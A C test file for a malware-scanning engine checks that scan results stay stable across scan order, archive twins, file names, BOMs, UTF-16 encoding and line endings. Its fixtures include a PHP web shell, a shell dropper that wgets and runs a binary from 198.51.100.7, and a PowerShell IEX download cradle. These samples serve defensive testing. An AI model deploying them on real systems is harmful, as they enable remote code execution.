/*
 * plan_pipeline.c - rows of the owner's test plan (2026-12-01, /mnt/games/kofeng-test-plan-pipeline-uncoat-script.txt, PHAN 1 and PHAN 4) that no existing
 * test asserts, through the public API (kscan_bytes) against the release database (build/release/databases: it carries the container
 * routines the test database does not; hostile_engine.h's HE_DB is the same choice). Every object is built here from bytes: the
 * x86-64 stager of caps_fix.h in an ELF, containers from tests/lib/ctr_writers.h, short script texts. The mapping of the other rows of PHAN 1 and 4 to the
 * existing tests is in the package's MAPPING list.
 *
 * WHAT IS COMPARED. A SNAPSHOT of what the engine said about each object of a tree (kof_result: broken, examined, entry_kind, level, the verdict and its
 * name, the infected count, subtype / subfamily / lang_known, region count and format, the anomaly word, diagnoses, lineage records, analysis_moot,
 * verdict_incomplete, stands_for_parent, image_fmt). Two snapshots are equal when every one of those is.
 *
 * ROWS
 *   PLAN-1.6    every field of sc->obj is cleared between objects: B scanned after A (a container whose tree fills the scanner) equals B scanned alone on a
 *               fresh scanner, for every B of the set
 *   PLAN-1.7    deterministic whatever the batch order: the set scanned forwards, backwards and in a seeded shuffle, on one scanner per order, gives the
 *               same snapshot for each object
 *   PLAN-1.13   a zip with two members of identical bytes: both members reach the host as objects, with the same snapshot (the behaviour chosen is
 *               pinned: both reported, neither silently dropped)
 *   PLAN-4.1    a byte order mark before a shebang does not lose the script's kind (subtype / subfamily / lang_known equal to the text without it)
 *   PLAN-4.4    no guess from the name: the same bytes (a php text, a shell text, the ELF) scanned under the names x.php, x.txt, x.jpg, x.exe and x give the
 *               same snapshot (names aside)
 *   PLAN-4.6    a shell text in UTF-16LE with a BOM is recognised as the same kind as the same text in UTF-8 (a PowerShell text has no named
 *               interpreter and is unrecognised by design). 4.1 and 4.6 read the kind from kof_script_sniff / kof_script_parse: kof_result.lang_known
 *               carries only a language declared for a view (test error of the first run, fixed)
 *   PLAN-4.31   CR, LF and CRLF line ends of the same script give the same snapshot
 * Why the old tests missed these: (b) scan_bytes_api.c repeats the SAME object, never a different one after a full tree; no test compared batch orders, a
 * zip of twin members, or the line-end / BOM / UTF-16 twins of one script.
 */
#include "../caps_fix.h"
#include "../../lib/ctr_writers.h"
#include "../../../libkofeng/analyzers/parsers/scripts/script_parse.h"
#include <kofmod/script.h>
#include "../../lib/plan_kit.h"

#define SN_MAX 16u
struct snap1 {
	char name[96];
	uint32_t broken, examined, entry_kind, level, n_infected, n_region, n_diag, n_lineage;
	uint8_t has_verdict, subtype, subfamily, lang_known, region_fmt, anomaly_fmt, moot, incomplete, stands, image_fmt;
	uint64_t anomalies;
	char verdict[232];
};
struct snap { unsigned n; struct snap1 o[SN_MAX]; };

static int on_obj(const char *name, const void *bytes, uint64_t len, const struct kof_result *r, void *user)
{
	struct snap *s = user;
	struct snap1 *o;

	(void)bytes; (void)len;
	if (s->n >= SN_MAX)
		return 0;
	o = &s->o[s->n++];
	memset(o, 0, sizeof *o);
	snprintf(o->name, sizeof o->name, "%s", name ? name : "");
	o->broken = r->broken;
	o->examined = r->examined;
	o->entry_kind = r->entry_kind;
	o->level = r->level;
	o->n_infected = r->n_infected;
	o->n_region = r->n_region;
	o->n_diag = r->n_diag;
	o->n_lineage = r->n_lineage;
	o->has_verdict = r->has_verdict;
	o->subtype = r->subtype;
	o->subfamily = r->subfamily;
	o->lang_known = r->lang_known;
	o->region_fmt = r->region_fmt;
	o->anomaly_fmt = r->anomaly_fmt;
	o->anomalies = r->anomalies;
	o->moot = r->analysis_moot;
	o->incomplete = r->verdict_incomplete;
	o->stands = r->stands_for_parent;
	o->image_fmt = r->image_fmt;
	if (r->has_verdict)
		snprintf(o->verdict, sizeof o->verdict, "%s", r->verdict.name);
	return 0;
}

static void opts(struct kof_scan_option *o)
{
	memset(o, 0, sizeof *o);
	o->max_produced_bytes = 64u << 20;
	o->max_resident_bytes = 256u << 20;
	o->max_object_bytes = 64u << 20;
}

static int scan(kof_scanner *sc, const uint8_t *b, uint64_t n, const char *name, struct snap *s)
{
	struct kof_scan_option o;

	memset(s, 0, sizeof *s);
	opts(&o);
	return kscan_bytes(sc, b, n, name, &o, on_obj, s);
}

/* The first field that differs (names compared only when `names`), or NULL. */
static const char *snap1_diff(const struct snap1 *a, const struct snap1 *b, int names)
{
	if (names && strcmp(a->name, b->name)) return "name";
	if (a->broken != b->broken) return "broken";
	if (a->examined != b->examined) return "examined";
	if (a->entry_kind != b->entry_kind) return "entry_kind";
	if (a->level != b->level) return "level";
	if (a->n_infected != b->n_infected) return "n_infected";
	if (a->n_region != b->n_region) return "n_region";
	if (a->n_diag != b->n_diag) return "n_diag";
	if (a->n_lineage != b->n_lineage) return "n_lineage";
	if (a->has_verdict != b->has_verdict) return "has_verdict";
	if (strcmp(a->verdict, b->verdict)) return "verdict";
	if (a->subtype != b->subtype) return "subtype";
	if (a->subfamily != b->subfamily) return "subfamily";
	if (a->lang_known != b->lang_known) return "lang_known";
	if (a->region_fmt != b->region_fmt) return "region_fmt";
	if (a->anomaly_fmt != b->anomaly_fmt || a->anomalies != b->anomalies) return "anomalies";
	if (a->moot != b->moot) return "analysis_moot";
	if (a->incomplete != b->incomplete) return "verdict_incomplete";
	if (a->stands != b->stands) return "stands_for_parent";
	if (a->image_fmt != b->image_fmt) return "image_fmt";
	return NULL;
}

static const char *snap_diff(const struct snap *a, const struct snap *b, unsigned *at)
{
	unsigned i;

	*at = 0;
	if (a->n != b->n)
		return "object count";
	for (i = 0; i < a->n; i++) {
		const char *d = snap1_diff(&a->o[i], &b->o[i], 1);

		if (d) {
			*at = i;
			return d;
		}
	}
	return NULL;
}

/* ---- the objects ------------------------------------------------------------------------------------------------ */

static uint8_t elf_img[1u << 16];
static uint64_t elf_len;
static const char php_lf[] = "<?php\n$c = $_GET['c'];\nsystem($c);\necho base64_decode('aGVsbG8=');\n?>\n";
static const char sh_txt[] = "#!/bin/sh\ncd /tmp || cd /var/run\nwget http://198.51.100.7/x -O x\nchmod +x x\n./x\n";
static const char psh_txt[] = "$u = 'http://198.51.100.7/a.ps1'\r\nIEX (New-Object Net.WebClient).DownloadString($u)\r\n";
static uint8_t zip_img[1u << 17];
static uint64_t zip_len;
static uint8_t twin_zip[1u << 17];
static uint64_t twin_len;
static uint8_t rnd_img[4096];

static void build_objects(void)
{
	static uint8_t code[4096];
	unsigned n = cf_stager64(code, 0), i;
	struct cw w;
	struct cw_ent e[2];
	uint64_t x = 0x243f6a8885a308d3ull;

	elf_len = cf_elf64(elf_img, sizeof elf_img, code, n);
	memset(&w, 0, sizeof w);
	memset(e, 0, sizeof e);
	e[0].name = "stager.elf";
	e[0].data = elf_img;
	e[0].len = elf_len;
	e[1].name = "page.php";
	e[1].data = php_lf;
	e[1].len = sizeof php_lf - 1;
	cw_zip(&w, e, 2, NULL, NULL);
	zip_len = w.oom || w.n > sizeof zip_img ? 0 : w.n;
	if (zip_len)
		memcpy(zip_img, w.p, (size_t)zip_len);
	cw_free(&w);
	memset(e, 0, sizeof e);
	e[0].name = "one.elf";
	e[0].data = elf_img;
	e[0].len = elf_len;
	e[1].name = "two.elf";
	e[1].data = elf_img;
	e[1].len = elf_len;
	cw_zip(&w, e, 2, NULL, NULL);
	twin_len = w.oom || w.n > sizeof twin_zip ? 0 : w.n;
	if (twin_len)
		memcpy(twin_zip, w.p, (size_t)twin_len);
	cw_free(&w);
	for (i = 0; i < sizeof rnd_img; i++) {
		x ^= x << 13; x ^= x >> 7; x ^= x << 17;
		rnd_img[i] = (uint8_t)x;
	}
}

struct objdef { const char *name; const uint8_t *b; uint64_t n; };
static struct objdef set[6];
static unsigned n_set;

static void build_set(void)
{
	n_set = 0;
	set[n_set++] = (struct objdef){ "elf", elf_img, elf_len };
	set[n_set++] = (struct objdef){ "php", (const uint8_t *)php_lf, sizeof php_lf - 1 };
	set[n_set++] = (struct objdef){ "zip", zip_img, zip_len };
	set[n_set++] = (struct objdef){ "sh", (const uint8_t *)sh_txt, sizeof sh_txt - 1 };
	set[n_set++] = (struct objdef){ "psh", (const uint8_t *)psh_txt, sizeof psh_txt - 1 };
	set[n_set++] = (struct objdef){ "rnd", rnd_img, sizeof rnd_img };
}

/* ---- the rows ---------------------------------------------------------------------------------------------------- */

static void obj_state(kof_engine *eng)
{
	unsigned i, at;

	PK_ROW("PLAN-1.6", "B after A (a full container tree) == B alone on a fresh scanner, for every B of the set");
	for (i = 0; i < n_set; i++) {
		kof_scanner *fresh = kscan_new(eng), *used = kscan_new(eng);
		struct snap alone, after, a;
		const char *d;

		PK(fresh && used, "kscan_new refused");
		if (!fresh || !used) {
			kscan_free(fresh);
			kscan_free(used);
			break;
		}
		scan(fresh, set[i].b, set[i].n, set[i].name, &alone);
		scan(used, zip_img, zip_len, "A", &a);
		scan(used, elf_img, elf_len, "A2", &a);
		scan(used, set[i].b, set[i].n, set[i].name, &after);
		d = snap_diff(&alone, &after, &at);
		PK(alone.n > 0 && d == NULL, "B=%s: %s differs at object %u (%s): alone n=%u, after A n=%u", set[i].name, d ? d : "-", at,
		   at < alone.n ? alone.o[at].name : "?", alone.n, after.n);
		kscan_free(fresh);
		kscan_free(used);
	}
	PK_END();
}

static void batch_order(kof_engine *eng)
{
	static const unsigned shuffled[6] = { 3, 0, 5, 1, 4, 2 };
	struct snap ref[6], got;
	unsigned k, i, at;

	PK_ROW("PLAN-1.7", "the same set scanned forwards, backwards and shuffled (seeded) gives the same snapshot per object");
	for (k = 0; k < 3; k++) {
		kof_scanner *sc = kscan_new(eng);

		PK(sc != NULL, "kscan_new refused");
		if (!sc)
			break;
		for (i = 0; i < n_set; i++) {
			unsigned j = k == 0 ? i : k == 1 ? n_set - 1u - i : shuffled[i];
			const char *d;

			if (k == 0) {
				scan(sc, set[j].b, set[j].n, set[j].name, &ref[j]);
				continue;
			}
			scan(sc, set[j].b, set[j].n, set[j].name, &got);
			d = snap_diff(&ref[j], &got, &at);
			PK(d == NULL, "order %s: object %s: %s differs at tree object %u", k == 1 ? "backwards" : "shuffled", set[j].name, d ? d : "-", at);
		}
		kscan_free(sc);
	}
	PK_END();
}

static void twin_members(kof_engine *eng)
{
	kof_scanner *sc = kscan_new(eng);
	struct snap s;
	unsigned i, one = SN_MAX, two = SN_MAX;
	const char *d = "not found";

	PK_ROW("PLAN-1.13", "a zip of two members with identical bytes: both members reported, same snapshot");
	PK(sc != NULL && twin_len > 0, "kscan_new refused or the zip was not built");
	if (!sc || !twin_len) {
		kscan_free(sc);
		PK_END();
		return;
	}
	scan(sc, twin_zip, twin_len, "twins", &s);
	for (i = 0; i < s.n; i++) {
		if (strstr(s.o[i].name, "one.elf"))
			one = i;
		if (strstr(s.o[i].name, "two.elf"))
			two = i;
	}
	PK(one < s.n && two < s.n, "members reported: one.elf %s, two.elf %s (%u objects in the tree)", one < s.n ? "yes" : "NO", two < s.n ? "yes" : "NO", s.n);
	if (one < s.n && two < s.n)
		d = snap1_diff(&s.o[one], &s.o[two], 0);
	PK(d == NULL, "the twin members differ: %s", d ? d : "-");
	kscan_free(sc);
	PK_END();
}

/* A copy of `t` with every "\n" written as `eol` (and a "\r\n" in `t` taken as one line end). */
static size_t reline(const char *t, const char *eol, char *out, size_t cap)
{
	size_t n = 0, el = strlen(eol);

	for (; *t && n + el < cap; t++) {
		if (*t == '\r' && t[1] == '\n')
			continue;
		if (*t == '\n') {
			memcpy(out + n, eol, el);
			n += el;
		} else
			out[n++] = *t;
	}
	return n;
}

struct kind_of { int sniff; unsigned kind, subtype; };

/* What the engine's script parser says the bytes are: the one reader of a root text's language. */
static struct kind_of kind_of(const uint8_t *b, size_t n)
{
	struct kind_of k;
	struct kof_script_info *info = calloc(1, sizeof *info);
	struct kof_obj_ctx ctx;
	kof_buf buf = kof_buf_make(b, n);

	memset(&k, 0, sizeof k);
	memset(&ctx, 0, sizeof ctx);
	k.sniff = kof_script_sniff(buf);
	if (info && k.sniff && kof_script_parse(buf, info, &ctx) == 1) {
		k.kind = info->kind;
		k.subtype = ctx.subtype;
	}
	free(info);
	return k;
}

static void script_twins(kof_engine *eng)
{
	kof_scanner *sc = kscan_new(eng);
	static char a[4096], b[4096], c[4096];
	static uint8_t u16[8192];
	struct snap sa, sb, sc_;
	size_t na, nb, nc, i;
	const char *d;
	unsigned at;
	const char *texts[2] = { php_lf, sh_txt };

	if (!sc) {
		PK_ROW("PLAN-4.31", "CR / LF / CRLF twins of one script give the same snapshot");
		PK(0, "kscan_new refused");
		PK_END();
		return;
	}
	PK_ROW("PLAN-4.31", "CR / LF / CRLF twins of one script give the same snapshot");
	for (i = 0; i < 2; i++) {
		na = reline(texts[i], "\n", a, sizeof a);
		nb = reline(texts[i], "\r\n", b, sizeof b);
		nc = reline(texts[i], "\r", c, sizeof c);
		scan(sc, (const uint8_t *)a, na, "t", &sa);
		scan(sc, (const uint8_t *)b, nb, "t", &sb);
		scan(sc, (const uint8_t *)c, nc, "t", &sc_);
		d = snap_diff(&sa, &sb, &at);
		PK(d == NULL, "%s: LF vs CRLF: %s differs at object %u (lang_known %u/%u subtype %u/%u)", i ? "sh" : "php", d ? d : "-", at, sa.o[0].lang_known,
		   sb.o[0].lang_known, sa.o[0].subtype, sb.o[0].subtype);
		d = snap_diff(&sa, &sc_, &at);
		PK(d == NULL, "%s: LF vs CR: %s differs at object %u (lang_known %u/%u subtype %u/%u)", i ? "sh" : "php", d ? d : "-", at, sa.o[0].lang_known,
		   sc_.o[0].lang_known, sa.o[0].subtype, sc_.o[0].subtype);
	}
	PK_END();

	/* The kind of a ROOT text is the script parser's answer (kof_script_info.kind, ctx.subtype): kof_result.lang_known / subtype carry only a
	 * language DECLARED for a view (kofresult.h, scan_pipeline.c), so they are 0 for any root text and cannot say what the row asks. */
	PK_ROW("PLAN-4.1", "a UTF-8 BOM before a shebang keeps the script's kind (kof_script_sniff / kof_script_parse)");
	na = sizeof sh_txt - 1;
	memcpy(a, "\xEF\xBB\xBF", 3);
	memcpy(a + 3, sh_txt, na);
	{
		struct kind_of k0 = kind_of((const uint8_t *)sh_txt, na), k1 = kind_of((const uint8_t *)a, na + 3);

		PK(k0.sniff && k0.kind != KOF_SCRIPT_ANY, "the text without a BOM: sniff %d kind %u (the row needs a named kind to compare with)", k0.sniff, k0.kind);
		PK(k1.sniff == k0.sniff && k1.kind == k0.kind && k1.subtype == k0.subtype, "without BOM: sniff %d kind %u subtype %u; with BOM: sniff %d kind %u subtype %u",
		   k0.sniff, k0.kind, k0.subtype, k1.sniff, k1.kind, k1.subtype);
	}
	PK_END();

	/* A PowerShell text names no interpreter (no "#!", no PHP tag) and stays unrecognised by design (script_parse.h), so the twin is the shell text. */
	PK_ROW("PLAN-4.6", "a shell text in UTF-16LE with a BOM is the same kind as in UTF-8 (kof_script_sniff / kof_script_parse)");
	na = sizeof sh_txt - 1;
	u16[0] = 0xFF;
	u16[1] = 0xFE;
	for (i = 0; i < na; i++) {
		u16[2 + 2 * i] = (uint8_t)sh_txt[i];
		u16[3 + 2 * i] = 0;
	}
	{
		struct kind_of k0 = kind_of((const uint8_t *)sh_txt, na), k1 = kind_of(u16, 2 + 2 * na);

		PK(k1.sniff == k0.sniff && k1.kind == k0.kind && k1.subtype == k0.subtype, "UTF-8: sniff %d kind %u subtype %u; UTF-16LE+BOM: sniff %d kind %u subtype %u",
		   k0.sniff, k0.kind, k0.subtype, k1.sniff, k1.kind, k1.subtype);
	}
	PK_END();
	kscan_free(sc);
}

static void name_blind(kof_engine *eng)
{
	static const char *const names[5] = { "x.php", "x.txt", "x.jpg", "x.exe", "x" };
	kof_scanner *sc = kscan_new(eng);
	unsigned i, k, j;

	PK_ROW("PLAN-4.4", "the same bytes under names x.php / x.txt / x.jpg / x.exe / x give the same snapshot (no guess from the extension)");
	PK(sc != NULL, "kscan_new refused");
	for (i = 0; sc && i < 3; i++) {
		const struct objdef *o = i == 0 ? &set[1] : i == 1 ? &set[3] : &set[0];
		struct snap ref, got;

		scan(sc, o->b, o->n, names[0], &ref);
		for (k = 1; k < 5; k++) {
			const char *d = NULL;

			scan(sc, o->b, o->n, names[k], &got);
			if (got.n != ref.n)
				d = "object count";
			for (j = 0; !d && j < ref.n; j++)
				d = snap1_diff(&ref.o[j], &got.o[j], 0);
			PK(d == NULL, "%s as %s vs %s: %s differs (lang_known %u/%u subtype %u/%u)", o->name, names[0], names[k], d ? d : "-",
			   ref.n ? ref.o[0].lang_known : 0, got.n ? got.o[0].lang_known : 0, ref.n ? ref.o[0].subtype : 0, got.n ? got.o[0].subtype : 0);
		}
	}
	kscan_free(sc);
	PK_END();
}

/* The rows that fail today, each with the known-defect id of its sink (adv_kit.h, KNOWN FAILURES; measured 2026-12-01 on main). */
static const struct adv_known KNOWN[] = {
	/* KNOWN DEFECT PLAN-SNIFFENC (2026-12-01, M): row PLAN-4.1 pins it */
	{ "PLAN-4.1", "PLAN-SNIFFENC" },
	/* KNOWN DEFECT PLAN-SNIFFENC (2026-12-01, M): row PLAN-4.6 pins it */
	{ "PLAN-4.6", "PLAN-SNIFFENC" },
};

int main(int argc, char **argv)
{
	kof_engine *eng;

	adv_known_set(KNOWN, (unsigned)(sizeof KNOWN / sizeof *KNOWN));
	build_objects();
	build_set();
	eng = keng_open(argc > 1 ? argv[1] : "build/release/databases");
	if (!eng) {
		printf("plan_pipeline: the test database did not open\n");
		return 1;
	}
	PK_SKIP("PLAN-1.1", "stage order once per object: needs a probe module that notes its stage at every stage; a new module in tests/sigs changes the test database every other test reads - may one be added?");
	PK_SKIP("PLAN-1.8", "sc->mod cleared between modules: needs two cooperating probe modules (one leaves state, the next reads it) in tests/sigs - may they be added?");
	obj_state(eng);
	batch_order(eng);
	twin_members(eng);
	script_twins(eng);
	name_blind(eng);
	keng_close(eng);
	return pk_summary("plan_pipeline");
}
